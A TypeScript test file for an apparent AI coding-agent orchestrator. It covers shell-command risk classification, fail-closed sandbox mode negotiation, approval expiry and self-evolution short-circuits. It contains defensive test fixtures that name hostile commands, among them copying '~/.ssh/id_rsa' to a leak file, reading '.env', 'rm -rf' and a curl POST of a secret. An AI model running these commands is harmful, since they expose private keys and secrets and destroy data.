import { afterEach, describe, expect, test } from "bun:test";
import { Database } from "bun:sqlite";
import { spawnSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { PermissionPolicyManager } from "../src/agent/core/permission_policy.ts";
import { selectNegotiatedAcpMode } from "../src/agent/execution/execution_boundary.ts";
import { deriveAcpExecutionOutcome, reduceExecutionOutcome } from "../src/agent/execution/outcome.ts";
import { AutoEvolutionRunner } from "../src/agent/orchestration/auto_evolution_runner.ts";
import {
  AcpExecutor,
  classifyAcpShellRisk,
  isSafeReadOnlyShellCommand,
} from "../src/agent/orchestration/executors/acp_executor.ts";
import { SelfEvolutionService } from "../src/agent/orchestration/self_evolution_service.ts";
import { TraceStore } from "../src/agent/observability/trace_store.ts";
import { LocalFileSecretStore } from "../src/kernel/cred_broker.ts";
import { KernelDatabase } from "../src/kernel/db.ts";
import { PermissionPolicyStore, SideEffectLedger } from "../src/kernel/tool_gateway.ts";
import { bootstrapAssistant, loadConfig } from "../src/main.ts";

const MIGRATIONS_DIR = path.resolve(import.meta.dir, "../migrations");
const tempDirs: string[] = [];
const cleanups: Array<() => Promise<void> | void> = [];

function makeTempDir(prefix: string): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function runGit(cwd: string, args: string[]): string {
  const res = spawnSync("git", args, { cwd, encoding: "utf8" });
  if (res.status !== 0) {
    throw new Error(`git ${args.join(" ")} failed: ${res.stderr || res.stdout}`);
  }
  return (res.stdout ?? "").trim();
}

function createTempGitRepo(prefix = "pa-phase1-repo-"): string {
  const repo = makeTempDir(prefix);
  runGit(repo, ["init"]);
  runGit(repo, ["config", "user.email", "test@example.com"]);
  runGit(repo, ["config", "user.name", "Test User"]);
  fs.mkdirSync(path.join(repo, "assistant/src/agent/core"), { recursive: true });
  fs.writeFileSync(path.join(repo, "assistant/src/agent/core/sample.ts"), "export const sample = 1;\n", "utf8");
  runGit(repo, ["add", "."]);
  runGit(repo, ["commit", "-m", "init"]);
  return repo;
}

async function waitFor<T>(fn: () => T | null | undefined, timeoutMs = 6000): Promise<T> {
  const deadline = Date.now() + timeoutMs;
  while (Date.now() < deadline) {
    const hit = fn();
    if (hit) return hit;
    await new Promise((r) => setTimeout(r, 25));
  }
  throw new Error(`Timed out after ${timeoutMs}ms waiting for condition.`);
}

function createPhase1MockAcpBinary(dir: string, logFile: string, modesFile?: string): string {
  const binPath = path.join(dir, "mock-acp-phase1");
  const script = `#!/usr/bin/env bun
import fs from "node:fs";
import readline from "node:readline";

const args = process.argv.slice(2);
const logFile = ${JSON.stringify(logFile)};
const appendLog = (entry) => fs.appendFileSync(logFile, JSON.stringify(entry) + "\\n");

if (args.includes("--version")) { console.log("codex-acp 1.0.0-phase1-mock"); process.exit(0); }
if (args[0] === "login" && args.includes("--status")) { console.log("Logged in"); process.exit(0); }

const modeConfigPath = ${JSON.stringify(modesFile ?? "")};
const readModeCfg = () => {
  if (!modeConfigPath || !fs.existsSync(modeConfigPath)) return {};
  try { return JSON.parse(fs.readFileSync(modeConfigPath, "utf8")); } catch { return {}; }
};

const send = (obj) => process.stdout.write(JSON.stringify(obj) + "\\n");
let rpcId = 900;
const pendingReplies = new Map();
const askClient = (method, params) => new Promise((resolve) => {
  const id = rpcId++;
  pendingReplies.set(String(id), resolve);
  send({ jsonrpc: "2.0", id, method, params });
});

const rl = readline.createInterface({ input: process.stdin, crlfDelay: Infinity });
rl.on("line", async (raw) => {
  const line = raw.trim();
  if (!line) return;
  let msg;
  try { msg = JSON.parse(line); } catch { return; }
  if (msg.id !== undefined && msg.method === undefined) {
    const fn = pendingReplies.get(String(msg.id));
    if (fn) { pendingReplies.delete(String(msg.id)); fn(msg.result ?? msg.error ?? null); }
    return;
  }
  if (msg.method === "initialize") {
    send({ jsonrpc: "2.0", id: msg.id, result: { protocolVersion: 1, agentCapabilities: { loadSession: false } } });
    return;
  }
  if (msg.method === "session/new") {
    const cfg = readModeCfg();
    const res = { sessionId: "acp_p1_" + Math.random().toString(16).slice(2, 8) };
    if (cfg.modes) res.modes = cfg.modes;
    send({ jsonrpc: "2.0", id: msg.id, result: res });
    return;
  }
  if (msg.method === "session/set_mode") {
    const cfg = readModeCfg();
    appendLog({ event: "set_mode", modeId: msg.params?.modeId });
    if (cfg.rejectModes && cfg.rejectModes.includes(msg.params?.modeId)) {
      send({ jsonrpc: "2.0", id: msg.id, error: { code: -32602, message: "Invalid params" } });
      return;
    }
    send({ jsonrpc: "2.0", id: msg.id, result: {} });
    return;
  }
  if (msg.method === "session/set_config_option") {
    send({ jsonrpc: "2.0", id: msg.id, result: {} });
    return;
  }
  if (msg.method === "session/cancel") {
    appendLog({ event: "session_cancel", sessionId: msg.params?.sessionId });
    return;
  }
  if (msg.method === "session/prompt") {
    const sid = String(msg.params?.sessionId ?? "");
    const promptText = (msg.params?.prompt ?? []).map((b) => b?.text ?? "").join("\\n");
    const marker = promptText.indexOf("P1_SCENARIO:");
    const scenario = marker !== -1 ? JSON.parse(promptText.slice(marker + "P1_SCENARIO:".length).split("\\n")[0].trim()) : {};

    if (scenario.narrationBeforeTool) {
      send({ jsonrpc: "2.0", method: "session/update", params: { sessionId: sid, update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text: scenario.narrationBeforeTool } } } });
    }

    const results = [];
    for (const step of (scenario.steps || [])) {
      if (step.emitToolCall) {
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: sid,
            update: {
              sessionUpdate: "tool_call",
              toolCallId: step.toolCall.toolCallId,
              title: step.toolCall.title,
              name: step.toolCall.name,
              kind: step.toolCall.kind,
              status: "pending",
              rawInput: step.toolCall.rawInput,
            },
          },
        });
      }
      const reply = await askClient("session/request_permission", {
        sessionId: sid,
        title: step.title,
        toolCall: step.toolCall,
        options: [
          { optionId: "allow_once", name: "Allow once", kind: "allow_once" },
          { optionId: "allow_always", name: "Allow always", kind: "allow_always" },
          { optionId: "reject_once", name: "Reject once", kind: "reject_once" },
        ],
      });
      const chosen = reply?.outcome?.optionId ?? reply?.outcome?.outcome ?? "none";
      appendLog({ event: "perm_reply", stepId: step.stepId, chosen });
      results.push(step.stepId + "=" + chosen);
      if (step.emitToolCall) {
        const ok = chosen === "allow_once" || chosen === "allow_always";
        send({
          jsonrpc: "2.0",
          method: "session/update",
          params: {
            sessionId: sid,
            update: {
              sessionUpdate: "tool_call_update",
              toolCallId: step.toolCall.toolCallId,
              status: ok ? "completed" : "failed",
              rawOutput: ok ? "ok" : "permission denied or expired",
            },
          },
        });
      }
      if (chosen === "cancelled" && scenario.exitEmptyOnCancel) {
        send({ jsonrpc: "2.0", id: msg.id, result: { stopReason: "end_turn" } });
        return;
      }
    }

    if (scenario.finalText !== undefined) {
      if (scenario.finalText) {
        send({ jsonrpc: "2.0", method: "session/update", params: { sessionId: sid, update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text: scenario.finalText } } } });
      }
    } else {
      send({ jsonrpc: "2.0", method: "session/update", params: { sessionId: sid, update: { sessionUpdate: "agent_message_chunk", content: { type: "text", text: results.join(",") } } } });
    }
    send({ jsonrpc: "2.0", id: msg.id, result: { stopReason: scenario.stopReason || "end_turn" } });
  }
});
`;
  fs.writeFileSync(binPath, script, { mode: 0o755 });
  return binPath;
}

afterEach(async () => {
  while (cleanups.length > 0) {
    const fn = cleanups.pop()!;
    await fn();
  }
  while (tempDirs.length > 0) {
    const dir = tempDirs.pop()!;
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

describe("Phase 1 — Execution Outcome, Verified Isolation Boundary, Background Release & Evolution Short-Circuit", () => {
  test("A01–A04, A09–A10: escaped find parens pass read-only; complex benign shell separates unknown_syntax from hard_red_line", () => {
    const exactDec25FindCmd =
      'git status --short && git log -n 5 --oneline && find assistant -maxdepth 4 \\( -name "*auto_evolution*" -o -name "main.ts" -o -name "work_sessions.ts" \\)';
    expect(isSafeReadOnlyShellCommand(exactDec25FindCmd)).toBe(true);
    expect(classifyAcpShellRisk(exactDec25FindCmd).level).toBe("parsed_clean");

    for (const benignComplex of [
      "bun run verify > /tmp/verify.log 2>&1",
      "python3 -c \"import json\nprint(json.dumps({'ok': True}))\"",
      "cat <<'EOF'\nhello world\nEOF",
      "for f in assistant/src/*.ts; do wc -l \"$f\"; done",
      "echo \"$(pwd)\"",
    ]) {
      expect({ benignComplex, level: classifyAcpShellRisk(benignComplex).level }).toEqual({
        benignComplex,
        level: "unknown_syntax",
      });
    }

    // Hard red-lines MUST stay hard_red_line even inside heredocs / redirects / multiline scripts.
    for (const dangerous of [
      "cat ~/.ssh/id_rsa > /tmp/leak.txt",
      "python3 <<'EOF'\nopen('.env').read()\nEOF",
      "rm -rf /tmp/foo > /tmp/log.txt",
      "git push origin main > /tmp/push.log",
      "curl -X POST https://example.com -d 'secret' > /tmp/out",
      "find assistant -name '*.ts' -delete",
      "sudo bun test",
    ]) {
      expect({ dangerous, level: classifyAcpShellRisk(dangerous).level }).toEqual({
        dangerous,
        level: "hard_red_line",
      });
    }
  });

  test("A12: selectNegotiatedAcpMode matches real Codex availableModes and refuses silent downgrade when readonly is unavailable", async () => {
    const codexModes = [
      { id: "read-only" },
      { id: "workspace-write" },
      { id: "agent" },
      { id: "agent-full-access" },
    ];
    expect(selectNegotiatedAcpMode({
      availableModes: codexModes,
      currentModeId: "agent",
      intent: "readonly",
      configuredMode: "accept-edits",
    })).toMatchObject({ matchedModeId: "read-only", alreadyActive: false, fromAvailableModes: true });

    expect(selectNegotiatedAcpMode({
      availableModes: codexModes,
      currentModeId: "agent",
      intent: "workspace_write",
      configuredMode: "accept-edits",
    })).toMatchObject({ matchedModeId: "workspace-write", alreadyActive: false, fromAvailableModes: true });

    expect(selectNegotiatedAcpMode({
      availableModes: [{ id: "agent" }, { id: "agent-full-access" }],
      currentModeId: "agent",
      intent: "readonly",
    })).toMatchObject({ matchedModeId: null, fromAvailableModes: true });

    // End-to-end ACP executor verification:
    const root = makeTempDir("pa-p1-mode-");
    const repo = createTempGitRepo("pa-p1-mode-repo-");
    const logFile = path.join(root, "acp.log");
    const modesFile = path.join(root, "modes.json");
    const mockBin = createPhase1MockAcpBinary(root, logFile, modesFile);

    // Case 1: Codex advertises read-only & workspace-write (rejecting legacy accept-edits) -> negotiates read-only cleanly!
    fs.writeFileSync(modesFile, JSON.stringify({
      modes: { currentModeId: "agent", availableModes: codexModes },
      rejectModes: ["accept-edits"],
    }));
    const executor = new AcpExecutor({
      agentId: "codex",
      binaryPath: mockBin,
      mode: "accept-edits",
      worktreeIsolation: false,
    });
    cleanups.push(() => executor.dispose());

    const okRes = await executor.execute({
      workSession: { id: "ws_mode_ro", kind: "work", title: "Review", status: "active", channel: "work", dataClass: "personal", revision: 1, taskRevision: 1, taskSpecJson: "{}", lockedSlot: null, lockedProvider: null, lockedModel: null, isPrimary: false, toolClearCutoffMessageId: null, lastModelCallAt: null, botId: "alcor", spaceId: "default", createdAt: "", updatedAt: "" },
      prompt: `P1_SCENARIO:${JSON.stringify({
        narrationBeforeTool: "正在读取 diff...",
        steps: [{ stepId: "ro_check", emitToolCall: true, toolCall: { toolCallId: "ro1", title: "git diff", kind: "execute", rawInput: { command: "git status --short" } } }],
        finalText: '{"verdict":"approved","summary":"clean","findings":[]}',
      })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
      executionModeIntent: "readonly",
      requireVerifiedBoundary: true,
    });
    expect(okRes.error).toBeUndefined();
    expect(okRes.executionBoundary?.verified).toBe(true);
    expect(okRes.executionBoundary?.negotiatedMode).toBe("read-only");
    expect(okRes.finalMessageText).toBe('{"verdict":"approved","summary":"clean","findings":[]}');

    // Case 2: Agent only advertises unrestricted `agent` mode -> fails closed with isolation_unavailable!
    fs.writeFileSync(modesFile, JSON.stringify({
      modes: { currentModeId: "agent", availableModes: [{ id: "agent" }] },
    }));
    const failRes = await executor.execute({
      workSession: { id: "ws_mode_fail", kind: "work", title: "Review Fail", status: "active", channel: "work", dataClass: "personal", revision: 1, taskRevision: 1, taskSpecJson: "{}", lockedSlot: null, lockedProvider: null, lockedModel: null, isPrimary: false, toolClearCutoffMessageId: null, lastModelCallAt: null, botId: "alcor", spaceId: "default", createdAt: "", updatedAt: "" },
      prompt: `P1_SCENARIO:${JSON.stringify({ steps: [] })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
      executionModeIntent: "readonly",
      requireVerifiedBoundary: true,
    });
    expect(failRes.outcome?.kind).toBe("blocked");
    if (failRes.outcome?.kind === "blocked") {
      expect(failRes.outcome.reason).toBe("isolation_unavailable");
    }
    expect(failRes.error).toContain("验证隔离边界");
  });

  test("A02–A04, A09–A10, C01 & finalMessageText: verified isolated boundary allows complex benign shell, still blocks hard red-lines & persistent deny even with dangerouslySkipPermissions, and captures clean finalMessageText", async () => {
    const root = makeTempDir("pa-p1-iso-");
    const repo = createTempGitRepo("pa-p1-iso-repo-");
    const logFile = path.join(root, "acp-iso.log");
    const modesFile = path.join(root, "modes.json");
    const mockBin = createPhase1MockAcpBinary(root, logFile, modesFile);
    fs.writeFileSync(modesFile, JSON.stringify({
      modes: { currentModeId: "agent", availableModes: [{ id: "read-only" }, { id: "workspace-write" }, { id: "agent" }] },
    }));

    const db = new KernelDatabase({ dataDir: path.join(root, "data"), migrationsDir: MIGRATIONS_DIR });
    cleanups.push(() => db.close());
    const ledger = new SideEffectLedger(db);
    const policy = new PermissionPolicyManager(db, "autonomous");
    policy.addRule({ decision: "deny", pattern: "acp:execute:bun:test" });

    const executor = new AcpExecutor(
      {
        agentId: "codex",
        binaryPath: mockBin,
        mode: "accept-edits",
        worktreeIsolation: false,
        dangerouslySkipPermissions: true,
      },
      { ledger, approvalTtlMs: 80 },
      undefined,
      policy,
    );
    cleanups.push(() => executor.dispose());

    const ws = db.createSession({ kind: "work", title: "Isolated shell", channel: "work", dataClass: "personal", taskSpecJson: "{}" });
    const steps = [
      { stepId: "find_parens", emitToolCall: true, toolCall: { toolCallId: "t1", title: "find", kind: "execute", rawInput: { command: 'find assistant -maxdepth 4 \\( -name "*.ts" -o -name "*.json" \\)' } } },
      { stepId: "redirect_tmp", emitToolCall: true, toolCall: { toolCallId: "t2", title: "redirect", kind: "execute", rawInput: { command: "bun run verify > /tmp/p1-verify.log 2>&1" } } },
      { stepId: "heredoc", emitToolCall: true, toolCall: { toolCallId: "t3", title: "heredoc", kind: "execute", rawInput: { command: "python3 <<'EOF'\nprint(123)\nEOF" } } },
      { stepId: "denied_rule", emitToolCall: true, toolCall: { toolCallId: "t4", title: "bun test", kind: "execute", rawInput: { command: "bun test" } } },
      { stepId: "secret_redline", emitToolCall: true, toolCall: { toolCallId: "t5", title: "leak", kind: "execute", rawInput: { command: "cat ~/.ssh/id_rsa > /tmp/leak" } } },
    ];
    const res = await executor.execute({
      workSession: ws,
      prompt: `P1_SCENARIO:${JSON.stringify({ narrationBeforeTool: "先检查一下环境...", steps, finalText: '{"done":true}' })}`,
      dataClass: "personal",
      cwd: repo,
      worktreePath: repo,
      executionModeIntent: "workspace_write",
    });

    expect(res.executionBoundary?.verified).toBe(true);
    expect(res.executionBoundary?.environment).toBe("isolated");
    expect(res.finalMessageText).toBe('{"done":true}');
    expect(res.outputText).toContain("先检查一下环境...");

    const logLines = fs.readFileSync(logFile, "utf8").trim().split("\n").map((l) => JSON.parse(l) as { event: string; stepId?: string; chosen?: string });
    const replyByStep = Object.fromEntries(logLines.filter((e) => e.event === "perm_reply").map((e) => [e.stepId!, e.chosen!]));
    expect(replyByStep.find_parens).toBe("allow_once");
    expect(replyByStep.redirect_tmp).toBe("allow_once");
    expect(replyByStep.heredoc).toBe("allow_once");
    // Persistent deny rule & hard red-line MUST NOT be bypassed even when dangerouslySkipPermissions=true!
    expect(replyByStep.denied_rule).toBe("reject_once");
    expect(replyByStep.secret_redline).toBe("cancelled");
  });

  test("C01 & C05: approval expiry never falsely completes; background pause_and_release exits immediately and resumes on approve", async () => {
    const root = makeTempDir("pa-p1-bg-");
    const repo = createTempGitRepo("pa-p1-bg-repo-");
    const logFile = path.join(root, "acp-bg.log");
    const mockBin = createPhase1MockAcpBinary(root, logFile);
    const dataDir = path.join(root, "data");

    const app = bootstrapAssistant(
      { ...loadConfig(["--data-dir", dataDir, "--port", "0", "--provider", "mock"], {}), migrationsDir: MIGRATIONS_DIR },
      { secretStore: new LocalFileSecretStore(dataDir), disableBackgroundTimers: true, env: { ...process.env, AGY_BIN: mockBin } },
    );
    cleanups.push(async () => { await app.workSessions.quiesce().catch(() => undefined); app.shutdown(); });
    const base = app.server!.url.replace(/\/+$/, "");
    app.executorRouter.updateSettings({ codingExecutor: "acp", acpAgentId: "agy", acpMode: "accept-edits", acpWorktreeIsolation: false });
    app.permissionPolicy.setProfile("strict");

    // Part 1 (C01): Interactive wait approval expires -> agent exits end_turn with empty output -> MUST be paused (blocked: approval_expired), NEVER completed!
    app.executorRouter.acpExecutor.setPermissionBridge({
      ledger: app.toolGateway.ledger,
      approvalTtlMs: 90,
    });
    const expScenario = {
      exitEmptyOnCancel: true,
      steps: [{ stepId: "needs_approval", emitToolCall: true, toolCall: { toolCallId: "exp1", title: "Run workflow", name: "run_workflow", kind: "other" } }],
    };
    const wsExp = app.workSessions.spawnWorkSession({
      title: "Approval Expiry Replay",
      goal: `P1_SCENARIO:${JSON.stringify(expScenario)}`,
      profile: "coding",
      executor: "agy",
      acpAgentId: "agy",
      cwd: repo,
      worktreePath: repo,
    });
    await wsExp.completion;
    const expDetail = app.workSessions.getWorkSessionDetail(wsExp.workSession.id);
    expect(expDetail.session.status).toBe("paused");
    expect(expDetail.spec.lastOutcome?.kind).toBe("blocked");
    if (expDetail.spec.lastOutcome?.kind === "blocked") {
      expect(expDetail.spec.lastOutcome.reason).toBe("approval_expired");
    }

    // Part 2 (C05): Background pause_and_release releases child process immediately (< 2s) and survives orphan cleanup until approved & auto-resumed!
    app.executorRouter.acpExecutor.setPermissionBridge({
      ledger: app.toolGateway.ledger,
      approvalTtlMs: 30 * 60_000,
    });
    const bgScenario = {
      exitEmptyOnCancel: true,
      steps: [{ stepId: "bg_step", emitToolCall: true, toolCall: { toolCallId: "bg1", title: "Run workflow", name: "run_workflow", kind: "other" } }],
      finalText: "background-resumed-ok",
    };
    const startedMs = Date.now();
    const wsBg = app.workSessions.spawnWorkSession({
      title: "Background Pause Release",
      goal: `P1_SCENARIO:${JSON.stringify(bgScenario)}`,
      profile: "coding",
      executor: "agy",
      acpAgentId: "agy",
      cwd: repo,
      worktreePath: repo,
      backgroundApprovalPolicy: "pause_and_release",
    });
    await wsBg.completion;
    const elapsedMs = Date.now() - startedMs;
    expect(elapsedMs).toBeLessThan(5000);

    const bgDetail = app.workSessions.getWorkSessionDetail(wsBg.workSession.id);
    expect(bgDetail.session.status).toBe("paused");
    expect(bgDetail.spec.lastOutcome?.kind).toBe("blocked");
    expect(bgDetail.spec.pendingApprovalId).toBeTruthy();

    // Orphan cleaner MUST NOT prematurely expire a live resumableBackground approval!
    expect(app.executorRouter.acpExecutor.expireOrphanedPermissions()).toBe(0);

    const approvalId = bgDetail.spec.pendingApprovalId!;
    const approveRes = await fetch(`${base}/api/inbox/${approvalId}/approve`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ allowSimilar: true }),
    });
    expect(approveRes.status).toBe(200);
    const approveJson = await approveRes.json() as { acpDelivered: boolean; resumedWorkSessionId?: string };
    expect(approveJson.acpDelivered).toBe(false);
    expect(approveJson.resumedWorkSessionId).toBe(wsBg.workSession.id);

    const completed = await waitFor(() => {
      const d = app.workSessions.getWorkSessionDetail(wsBg.workSession.id);
      return d.session.status === "completed" ? d : null;
    });
    expect(completed.spec.lastFinalMessageText).toBe("background-resumed-ok");
  });

  test("D02, D03 & honest spans/actors: AutoEvolutionRunner short-circuits unchanged headSha and empty-commit patchSha256, records system actor, and blocks ok:false approved review", async () => {
    const root = makeTempDir("pa-p1-evo-");
    const repo = createTempGitRepo("pa-p1-evo-repo-");
    const dataDir = path.join(root, "data");
    fs.mkdirSync(dataDir, { recursive: true });

    const db = new KernelDatabase({ dataDir, migrationsDir: MIGRATIONS_DIR });
    cleanups.push(() => db.close());
    const traceStore = new TraceStore({ dataDir });
    cleanups.push(() => traceStore.close());
    const ledger = new SideEffectLedger(db);
    const selfEvolution = new SelfEvolutionService({
      dataDir,
      repoRoot: repo,
      db,
      ledger,
      verifyCommandRunner: async () => ({ ok: true, exitCode: 0, output: "verify ok", durationMs: 12 }),
    });
    const fakeDreaming = {
      getTraceStore: () => traceStore,
      enqueueTailNotice: () => undefined,
    };
    const fakeRoster = {
      getRosterSnapshot: () => ({
        generatedAt: new Date().toISOString(),
        entries: [
          { agentId: "agy", ready: true, enabled: true, nodeId: "local", roleTag: "general_coding", stats: { totalRuns: 1, completedRuns: 1, reworkCount: 0 } },
          { agentId: "codex", ready: true, enabled: true, nodeId: "local", roleTag: "strict_review", stats: { totalRuns: 1, completedRuns: 1, reworkCount: 0 } },
        ],
      }),
    };

    // Case 1 (D02): Same headSha on revision round 1 -> 0 extra verifyWorktree, 0 extra reviewerRunner!
    let verifySpyCount = 0;
    const origVerify = selfEvolution.verifyWorktree.bind(selfEvolution);
    selfEvolution.verifyWorktree = async (id: string) => {
      verifySpyCount += 1;
      return origVerify(id);
    };
    let reviewCalls = 0;
    let implCalls = 0;
    const runner = new AutoEvolutionRunner({
      db,
      selfEvolution,
      dreamingService: fakeDreaming as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["dreamingService"],
      acpCapabilityStore: fakeRoster as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["acpCapabilityStore"],
      traceStore,
      implementerRunner: async (_proposal, wtPath, opts) => {
        implCalls += 1;
        if (!opts?.feedback) {
          fs.writeFileSync(path.join(wtPath, "assistant/src/agent/core/sample.ts"), "export const sample = 2;\n", "utf8");
          runGit(wtPath, ["add", "."]);
          runGit(wtPath, ["commit", "-m", "feat: first pass"]);
        }
        // Revision round 1 makes NO commit (simulating silent no-op!)
        return { ok: true, summary: "done" };
      },
      reviewerRunner: async () => {
        reviewCalls += 1;
        return { ok: true, verdict: "changes_requested", summary: "fix needed", findings: ["fix bug A"] };
      },
    });

    const start1 = runner.startDirectProposal({
      title: "No-op revision short-circuit",
      summary: "Test same headSha short-circuit",
      rationale: "Avoid wasting verify/review on unchanged HEAD",
      targetFiles: ["assistant/src/agent/core/sample.ts"],
    });
    expect(start1.started).toBe(true);
    const res1 = await start1.completion!;
    expect(res1.proposal?.status).toBe("rejected");
    expect(implCalls).toBe(2);
    expect(verifySpyCount).toBe(1); // NEVER re-verified unchanged HEAD!
    expect(reviewCalls).toBe(1);    // NEVER re-reviewed unchanged HEAD!
    expect(res1.error).toContain("补丁指纹未变");

    // Verify audit event records actor="system" (NOT falsely "user") and phase span recorded error!
    const events = db.listAuditEvents(50);
    const rejEv = events.find((e) => e.eventType === "evolution.rejected" && (e.payload as { proposalId?: string }).proposalId === start1.proposal!.id);
    expect(rejEv?.actor).toBe("system");

    traceStore.flush();
    const traceDb = new Database(path.join(dataDir, "trace", "trace.sqlite"), { readonly: true });
    cleanups.push(() => traceDb.close());
    const spans = traceDb.query<{ name: string; status: string; error_code: string | null }, [string]>(
      "SELECT name, status, error_code FROM trace_spans WHERE task_id = ?",
    ).all(start1.proposal!.id);
    expect(spans.some((s) => s.name === "evolution.review" && s.status === "error")).toBe(true);

    // Case 2 (D03): Empty commit changes headSha while patchSha256 is identical -> STILL short-circuits!
    verifySpyCount = 0;
    reviewCalls = 0;
    const runnerEmptyCommit = new AutoEvolutionRunner({
      db,
      selfEvolution,
      dreamingService: fakeDreaming as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["dreamingService"],
      acpCapabilityStore: fakeRoster as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["acpCapabilityStore"],
      traceStore,
      implementerRunner: async (_proposal, wtPath, opts) => {
        if (!opts?.feedback) {
          fs.writeFileSync(path.join(wtPath, "assistant/src/agent/core/sample.ts"), "export const sample = 3;\n", "utf8");
          runGit(wtPath, ["add", "."]);
          runGit(wtPath, ["commit", "-m", "feat: pass"]);
        } else {
          runGit(wtPath, ["commit", "--allow-empty", "-m", "chore: empty revision"]);
        }
        return { ok: true, summary: "done" };
      },
      reviewerRunner: async () => {
        reviewCalls += 1;
        return { ok: true, verdict: "changes_requested", summary: "fix needed", findings: ["fix bug B"] };
      },
    });
    const start2 = runnerEmptyCommit.startDirectProposal({
      title: "Empty commit short-circuit",
      summary: "Test identical patchSha256 short-circuit",
      rationale: "Empty commits must not waste verify/review",
      targetFiles: ["assistant/src/agent/core/sample.ts"],
    });
    const res2 = await start2.completion!;
    expect(res2.proposal?.status).toBe("rejected");
    expect(verifySpyCount).toBe(1);
    expect(reviewCalls).toBe(1);

    // Case 3: Reviewer returning ok:false alongside verdict:"approved" MUST NEVER enter requestMergeApproval!
    const runnerBadReview = new AutoEvolutionRunner({
      db,
      selfEvolution,
      dreamingService: fakeDreaming as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["dreamingService"],
      acpCapabilityStore: fakeRoster as unknown as ConstructorParameters<typeof AutoEvolutionRunner>[0]["acpCapabilityStore"],
      traceStore,
      implementerRunner: async (_proposal, wtPath) => {
        fs.writeFileSync(path.join(wtPath, "assistant/src/agent/core/sample.ts"), "export const sample = 4;\n", "utf8");
        runGit(wtPath, ["add", "."]);
        runGit(wtPath, ["commit", "-m", "feat: pass 4"]);
        return { ok: true, summary: "done" };
      },
      reviewerRunner: async () => ({
        ok: false,
        verdict: "approved",
        summary: "failed reviewer mistakenly set approved",
        findings: [],
      }),
    });
    const start3 = runnerBadReview.startDirectProposal({
      title: "Guard broken approved review",
      summary: "Never approve when ok=false",
      rationale: "Prevent false approval gating",
      targetFiles: ["assistant/src/agent/core/sample.ts"],
    });
    const res3 = await start3.completion!;
    expect(res3.proposal?.status).toBe("rejected");
    expect(res3.proposal?.approvalId).toBeNull();
  });

  test("reduceExecutionOutcome maps every outcome kind consistently across DB, session, and trace", () => {
    expect(reduceExecutionOutcome({ kind: "succeeded" })).toMatchObject({ attemptStatus: "completed", sessionStatus: "completed", traceStatus: "ok" });
    expect(reduceExecutionOutcome({ kind: "blocked", reason: "approval_expired", detail: "expired" })).toMatchObject({ attemptStatus: "paused", sessionStatus: "paused", traceStatus: "error" });
    expect(reduceExecutionOutcome({ kind: "failed", reason: "boom", retryable: false })).toMatchObject({ attemptStatus: "failed", sessionStatus: "paused", traceStatus: "error" });
    expect(reduceExecutionOutcome({ kind: "cancelled", reason: "superseded" })).toMatchObject({ attemptStatus: "superseded", sessionStatus: "cancelled", traceStatus: "aborted" });
    expect(deriveAcpExecutionOutcome({
      taskId: "w1",
      attemptId: "a1",
      taskRevision: 1,
      stopReason: "end_turn",
      cancelled: false,
      permissionExpiredCount: 1,
      permissionDeniedCount: 0,
      lastPermissionFailure: { kind: "expired", toolTitle: "find ...", approvalId: "apr_1" },
      changedFiles: [],
      toolSucceededCount: 0,
      toolFailedCount: 1,
      finalMessageText: "",
    })).toMatchObject({ kind: "blocked", reason: "approval_expired", approvalId: "apr_1" });
    // Ensure PermissionPolicyStore remains untouched/importable from kernel
    expect(typeof PermissionPolicyStore).toBe("function");
  });
});
